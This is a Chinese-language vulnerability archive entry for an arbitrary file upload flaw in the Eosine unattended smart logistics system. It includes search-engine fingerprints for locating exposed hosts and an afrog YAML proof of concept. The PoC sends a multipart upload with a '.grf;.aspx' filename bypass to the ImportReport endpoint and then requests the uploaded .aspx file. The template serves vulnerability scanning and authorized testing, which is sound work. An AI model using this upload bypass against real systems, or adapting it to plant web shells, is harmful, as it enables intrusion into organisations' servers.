---
title: 'eosine-sys-reportfile-fileupload: 易思无人值守智能物流系统Sys_ReportFile 文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: eosine-sys-reportfile-fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eosine-sys-reportfile-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/pCafYxPcpHfC4uEVulx712uG9KRnPw5OwZNY7T5gsN-WYgoEPnxoOi1bBxVcJirJy3nE0H8-skl2x_uZlMKIeRjVnxL--T2ZXzd8CrS786-8HEQO-2peh6fga5tZGT0gsxd9HkcdQnBgMUIw8LFrbbWrAnbtPkX-oyoe-Yyl
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F5.0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/hackzkaq/article/details/133172821
- https://cn-sec.com/archives/2062065.html
- https://cn-sec.com/archives/2185911.html
- https://blog.csdn.net/qq_53003652/article/details/133661797
- https://www.aqtd.com/nd.jsp?id=4868
- https://cn-sec.com/archives/2112612.html
- https://github.com/adminlove520/vulnerability/blob/main/Y12-1%E6%98%93%E6%80%9D-%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F-%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.pdf
---

# eosine-sys-reportfile-fileupload: 易思无人值守智能物流系统Sys_ReportFile 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pCafYxPcpHfC4uEVulx712uG9KRnPw5OwZNY7T5gsN-WYgoEPnxoOi1bBxVcJirJy3nE0H8-skl2x_uZlMKIeRjVnxL--T2ZXzd8CrS786-8HEQO-2peh6fga5tZGT0gsxd9HkcdQnBgMUIw8LFrbbWrAnbtPkX-oyoe-Yyl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：eosine-sys-reportfile-fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

易思无人值守智能物流系统是一款集成了人工智能、机器人技术和物联网技术的创新产品。易思无人值守智能物流系统Sys_ReportFile接口处存在文件上传漏洞fofa: "智能物流无人值守系统"zoomeye: app:"易思无人值守智能物流系统"

## PoC

```yaml
id: eosine-sys-reportfile-fileupload

info:
  name: 易思无人值守智能物流系统Sys_ReportFile 文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    易思无人值守智能物流系统是一款集成了人工智能、机器人技术和物联网技术的创新产品。易思无人值守智能物流系统Sys_ReportFile接口处存在文件上传漏洞
    fofa: "智能物流无人值守系统"
    zoomeye: app:"易思无人值守智能物流系统"
  reference:
    - https://mp.weixin.qq.com/s/e1kvv6tv9FP1-s5Oaizpqw
  tags: eosine,fileupload
  created: 2023/10/31

set:
  randName: randomLowercase(6)
  randBody: randomLowercase(56)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /Sys_ReportFile/ImportReport?encode={{randName}}
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; .filename=\"1234.grf;.aspx\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        {{randBody}}~111\r\n\
        \r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: true
  r1:
    request:
      method: GET
      path: /GRF/Custom/{{randName}}.aspx
    expression: response.status == 200 && response.body.bcontains(bytes(randBody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_eosine-sys-reportfile-fileupload-易思无人值守智能物流系统sys-reportfile-文件上传漏洞.yaml`](../../pocs/2025/2025_eosine-sys-reportfile-fileupload-易思无人值守智能物流系统sys-reportfile-文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eosine-sys-reportfile-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F5.0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/hackzkaq/article/details/133172821
- https://cn-sec.com/archives/2062065.html
- https://cn-sec.com/archives/2185911.html
- https://blog.csdn.net/qq_53003652/article/details/133661797
- https://www.aqtd.com/nd.jsp?id=4868
- https://cn-sec.com/archives/2112612.html
- https://github.com/adminlove520/vulnerability/blob/main/Y12-1%E6%98%93%E6%80%9D-%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F-%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.pdf
